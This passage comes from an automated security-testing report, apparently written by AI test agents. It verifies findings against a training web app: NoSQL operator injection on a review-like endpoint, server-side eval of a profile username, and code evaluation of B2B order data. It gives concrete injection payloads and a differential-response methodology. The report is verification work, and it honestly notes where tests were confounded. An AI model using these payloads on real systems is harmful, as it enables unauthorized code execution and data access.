Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-081"></a>
<details>
<summary>T-081: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 11
  path: /rest/products/reviews
  hypothesis: req.body.id is passed unsanitized into findOne/update filters; an object like {"$ne":-1} matches an
    arbitrary review instead of the exact one, causing a different success/failure pattern than a nonexistent id
    baseline.
- step: 17
  path: /rest/products/reviews
  hypothesis: req.body.id passed unsanitized into findOne/update filters; using {"$in":[id]} on a review account-1
    has not yet liked should succeed (200) like a direct id, while a nonexistent id fails (404), showing operator
    objects are evaluated as filters.
```

**Test agent's explanation** (not proof)

```text
The control-character probe on the 'id' input (steps 5-8) produced no backend engine error distinguishing break/balance pairs, so error-based injection proof is unavailable. The NoSQL operator_challenge controls (steps 12-13 and 18-19) are confounded by the route's own like-once business rule: the baseline request legitimately likes the review, so the immediately following $in-wrapped control on the same id always returns 403 'Not allowed' regardless of whether the operator syntax is evaluated as a filter — this is indistinguishable from the normal non-injected behavior and does not establish a true/false split attributable to injection. No distinct review id could be supplied to the generated controls (the tool enforces the plan's declared baseline id), and budget (2 decisions, 10 request actions) is insufficient to redesign a clean experiment. The evidence available (no engine error; confounded boolean controls) does not confirm or rule out the finding.
```

**Other observations** (not verified)

```text
req.body.id is passed unsanitized to db.reviewsCollection.findOne({_id:id}) and update filter per source at likeProductReviews.ts:25, matching the finding's described sink, but no runtime behavioural proof of operator-filter matching was obtained due to the like-once business-rule confound in available test identities/resources.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 13, where control 'true #1' was refused (HTTP 403)
Experiment without proof: the controls stopped at step 19, where control 'true #1' was refused (HTTP 403)
Derived request: POST /rest/products/reviews, resolved from the source before the test. Reason: server.ts:673 registers it for a handler of routes/likeProductReviews.ts
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 12 (observed). Baseline request with plain string id successfully liked review jT23xxCyamgmeFSBZ (200, likesCount incremented, likedBy updated), establishing normal behavior and consuming that review's like-once eligibility for this account.
QA interpretation from review 1. Step 13 (open). Positive control reused the same already-liked review id wrapped in {$in:[...]}, returning 403 'Not allowed' — this is consistent with the like-once idempotency check firing regardless of filter syntax, so it neither confirms nor refutes operator-based filter matching; a fresh target id was not tried despite remaining test budget.
QA interpretation from review 2. Step 12 (observed). Baseline like on id jT23xxCyamgmeFSBZ succeeds (200) and marks it liked by the test user.
QA interpretation from review 2. Step 13 (observed). Positive control reusing the same already-liked id with $in wrapper returns 403, confounded by the like-once business rule rather than disproving operator evaluation.
QA interpretation from review 2. Step 18 (observed). Retry with a fresh id (TQnDiW2MaZxyAAexA) as baseline succeeds (200), again marking it liked.
QA interpretation from review 2. Step 19 (observed). Positive control on the now-liked fresh id with $in wrapper again returns 403, repeating the same confound after feedback; remaining budget (1 step, 0 correction rounds) is insufficient to design a clean distinguishing test.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-008"></a>
<details>
<summary>T-008: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 38
  path: /profile
  hypothesis: 'Setting username to a #{...} expression via POST /profile causes eval() server-side; GET /profile
    then renders the evaluated arithmetic result instead of the literal text, proving server-side code execution.'
```

**Test agent's explanation** (not proof)

```text
POST /profile accepted a username containing a #{...} expression with the finding's marker, and GET /profile rendered output that varied exactly with the evaluated arithmetic result of the expression, not its literal text. True controls (multiplication results) and false controls (addition results) produced two stable, distinct response-length classes across two repetitions each, matching the expected eval() outputs precisely, consistent with routes/userProfile.ts:65 passing the username substring to eval().
```

**Other observations** (not verified)

```text
Scanner's engine-error probe (#{ etc.) triggered HTTP 500s rather than a distinguishable engine_error field, but the arithmetic-expression differential test independently confirmed eval() execution.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-050"></a>
<details>
<summary>T-050: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 38
  path: /profile
  hypothesis: 'Stored username wrapped as #{...} is passed to eval() in GET /profile; setting username to #{''vrf612d5ade:''+({{expression}})}
    via POST /profile should cause GET /profile to render the computed arithmetic result with the marker, proving
    server-side code execution.'
```

**Test agent's explanation** (not proof)

```text
Stored username containing #{...} is passed to eval() server-side at GET /profile. Setting username to #{'vrf612d5ade:'+(expr)} via POST /profile and reading it back via GET /profile produced response length differences consistent with the computed arithmetic result, repeated across two control pairs and a baseline, confirming code evaluation on the server.
```

**Other observations** (not verified)

```text
Response length differences correlate consistently with the evaluated arithmetic expression length across repeated true/false control pairs, confirming server-side eval execution.
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-2.png`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-3.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-049"></a>
<details>
<summary>T-049: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /b2b/v2/orders
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 20
  path: /b2b/v2/orders
  hypothesis: orderLinesData is evaluated server-side by notevil in a vm; sending an arithmetic expression should
    return its computed result, proving code evaluation.
- step: 33
  path: /b2b/v2/orders
  hypothesis: orderLinesData is evaluated as code; referencing an undefined name should throw a ReferenceError causing
    a different status than referencing a defined global name, proving code evaluation without needing reflected
    output.
```

**Test agent's explanation** (not proof)

```text
Code evaluation of orderLinesData by notevil in a vm is demonstrated: referencing an undefined/unknown name consistently raises a server error (500) while referencing a known global name (undefined, Number) returns success (200), across two repeated control pairs. This proves the input is evaluated as JavaScript code server-side. However, no computed arithmetic result was returned in any response body (responses are withheld/fixed-length), and no sandbox escape or observable side effect (e.g., reaching an out-of-band listener or returning a fresh computed value) was demonstrated, so full exploitation (code execution with attacker-visible effect/escape) is not confirmed.
```

**Other observations** (not verified)

```text
Engine error control-character probe did not confirm a syntax break (balanced counterparts also errored), consistent with evaluation rather than string/query concatenation.
All responses to orderLinesData payloads had identical status/length patterns driven only by whether the referenced name resolves, not by computed values, indicating output is not reflected to the client.
Experiment without proof: a syntax-breaking metacharacter raised an engine error but its balanced counterpart did too, so the break is not what caused it
Experiment without proof: fresh arithmetic results were not returned in the controls' answers
Experiment proof held: steps 34, 35, 36, 37, 38, 39, 40, 41
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 42 (observed). Repeated boolean name-error probe (two distinct unknown names vs two known globals, twice each) consistently showed 500 for unknown identifiers and 200 for known globals, establishing that orderLinesData is evaluated as JavaScript code server-side (ReferenceError distinguishable), without reflecting a computed value.
QA interpretation from review 1. Step 31 (open). Arithmetic-result experiment did not reflect any computed value in the response body (orderNo/paymentDue only), so code evaluation could not be confirmed via output reflection; this gap was properly addressed by the alternative name-error test instead of being left unresolved.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 7
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 42
  path: /profile
  hypothesis: 'The username field reaches eval() via the #{...} template marker in userProfile.ts:90 when usernameXssChallenge
    is enabled; sending #{...} with an embedded marker and arithmetic should cause the server to evaluate the expression
    and reflect its computed, marker-prefixed result on /profile.'
```

**Test agent's explanation** (not proof)

```text
The username field at routes/userProfile.ts:90 is passed through eval() when it matches the #{...} pattern (usernameXssChallenge path). Submitting #{'vrf3d07446c_'+(4891*1388)} vs #{'vrf3d07446c_'+(4891+1388)} produced stable, distinct response lengths (5137 vs 5134) across two repeated trials, matching the expected computed arithmetic results and diverging from the plain baseline (5124). This confirms the server evaluates attacker-supplied code rather than merely reflecting it, proving CWE-1336 code/template injection.
```

**Other observations** (not verified)

```text
The server-side eval() of the username field is gated behind the usernameXssChallenge feature flag, which was enabled in the running instance.
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-035-input-compiled-as-template-source-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>
